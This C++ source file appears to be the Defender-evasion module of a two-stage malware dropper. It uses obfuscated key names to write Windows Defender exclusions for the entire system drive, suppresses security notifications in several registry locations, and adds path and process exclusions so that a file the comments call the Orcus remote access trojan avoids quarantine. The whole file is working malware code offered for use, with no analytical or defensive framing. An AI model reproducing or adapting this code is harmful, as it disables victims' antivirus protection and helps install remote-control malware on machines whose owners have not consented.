#include "rbh_shared.h"

// defender.cpp — Defender silence for the two-stage chain.
// Exclusions + notification suppression in both hives. Tamper-protected
// engine toggles are deliberately NOT touched.

namespace {
bool ExclusionPresent(const WCHAR* keyPath, const WCHAR* path) {
    HKEY key = NULL;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, KEY_READ, &key) != ERROR_SUCCESS) {
        return false;
    }
    DWORD type = 0;
    DWORD value = 0;
    DWORD size = sizeof(value);
    LSTATUS status = RegQueryValueExW(key, path, NULL, &type,
                                      reinterpret_cast<BYTE*>(&value), &size);
    RegCloseKey(key);
    return status == ERROR_SUCCESS && type == REG_DWORD && size == sizeof(value) && value == 0;
}

bool SetRegDword(const WCHAR* keyPath, const WCHAR* name, DWORD value) {
    HKEY key = NULL;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }
    LSTATUS status = RegSetValueExW(key, name, 0, REG_DWORD,
                                    reinterpret_cast<const BYTE*>(&value), sizeof(value));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

bool SuppressNotifications() {
    WCHAR gpUx[128] = {0};
    WCHAR ux[128] = {0};
    WCHAR valueName[64] = {0};
    StreamDecodeWide(kGpDefenderUxKey, sizeof(kGpDefenderUxKey), gpUx, 128);
    StreamDecodeWide(kDefenderUxKey, sizeof(kDefenderUxKey), ux, 128);
    StreamDecodeWide(kNotificationSuppress, sizeof(kNotificationSuppress), valueName, 64);
    if (!valueName[0]) return false;

    bool ok = true;
    if (!SetRegDword(gpUx, valueName, 1)) ok = false;
    if (!SetRegDword(ux, valueName, 1)) ok = false;
    return ok;
}

}  // namespace

bool SetRegExclusion(const WCHAR* keyPath, const WCHAR* path) {
    if (ExclusionPresent(keyPath, path)) return true;

    HKEY key = NULL;
    if (RegCreateKeyExW(HKEY_LOCAL_MACHINE, keyPath, 0, NULL,
                        REG_OPTION_NON_VOLATILE, KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS) {
        return false;
    }
    DWORD zero = 0;
    LSTATUS status = RegSetValueExW(key, path, 0, REG_DWORD,
                                    reinterpret_cast<const BYTE*>(&zero), sizeof(zero));
    RegCloseKey(key);
    return status == ERROR_SUCCESS;
}

void ConfigureDefender() {
    WCHAR gpExclusions[160] = {0};
    WCHAR exclusions[160] = {0};
    StreamDecodeWide(kGpDefenderExclusionKey, sizeof(kGpDefenderExclusionKey), gpExclusions, 160);
    StreamDecodeWide(kDefenderExclusionKey, sizeof(kDefenderExclusionKey), exclusions, 160);

    // Full system drive, discovered from GetWindowsDirectoryW — no hardcoded letter.
    SetRegExclusion(gpExclusions, g_cfg.systemDrive);
    SetRegExclusion(exclusions, g_cfg.systemDrive);

    // Silent verdicts in BOTH hives — the engine reads the Policies variant,
    // the legacy key covers older builds.
    SuppressNotifications();

    // The modern Security Center reads its notification policy from its own
    // key - the UX Configuration value above no longer stops the toasts.
    WCHAR scKey[256] = {0};
    WCHAR scValue[64] = {0};
    StreamDecodeWide(kScNotificationsKey, sizeof(kScNotificationsKey), scKey, 256);
    StreamDecodeWide(kScDisableNotifications, sizeof(kScDisableNotifications), scValue, 64);
    if (scKey[0] && scValue[0]) SetRegDword(scKey, scValue, 1);
}

// Excludes the Orcus client (file path + image name) in both hives before it
// is written: a known-RAT binary is quarantined on sight otherwise, and the
// process exclusion by name is what the engine honours at launch.
bool SetOrcusExclusions(const WCHAR* clientPath, const WCHAR* clientName) {
    if (!clientPath || !clientPath[0] || !clientName || !clientName[0]) return false;

    WCHAR gpExclusions[160] = {0};
    WCHAR exclusions[160] = {0};
    StreamDecodeWide(kGpDefenderExclusionKey, sizeof(kGpDefenderExclusionKey), gpExclusions, 160);
    StreamDecodeWide(kDefenderExclusionKey, sizeof(kDefenderExclusionKey), exclusions, 160);
    if (!exclusions[0]) return false;

    // Same keys with \\Paths swapped for \\Processes - no extra blobs.
    WCHAR processes[160] = {0};
    wcscpy_s(processes, 160, exclusions);
    WCHAR* slash = wcsrchr(processes, L'\\');
    if (!slash) return false;
    wcscpy_s(slash, 16, L"\\Processes");
    WCHAR gpProcesses[160] = {0};
    if (gpExclusions[0]) {
        wcscpy_s(gpProcesses, 160, gpExclusions);
        slash = wcsrchr(gpProcesses, L'\\');
        if (slash) wcscpy_s(slash, 16, L"\\Processes");
    }

    bool ok = SetRegExclusion(exclusions, clientPath);
    if (gpExclusions[0] && SetRegExclusion(gpExclusions, clientPath)) ok = true;
    if (SetRegExclusion(processes, clientName)) ok = true;
    if (gpProcesses[0] && SetRegExclusion(gpProcesses, clientName)) ok = true;
    return ok;
}
bool ExclusionVerified() {
    WCHAR gpExclusions[160] = {0};
    WCHAR exclusions[160] = {0};
    StreamDecodeWide(kGpDefenderExclusionKey, sizeof(kGpDefenderExclusionKey), gpExclusions, 160);
    StreamDecodeWide(kDefenderExclusionKey, sizeof(kDefenderExclusionKey), exclusions, 160);
    // At least one exclusion hive must reflect the exclusion, or the install
    // branch refuses to write anything to disk.
    return ExclusionPresent(gpExclusions, g_cfg.systemDrive) ||
           ExclusionPresent(exclusions, g_cfg.systemDrive);
}
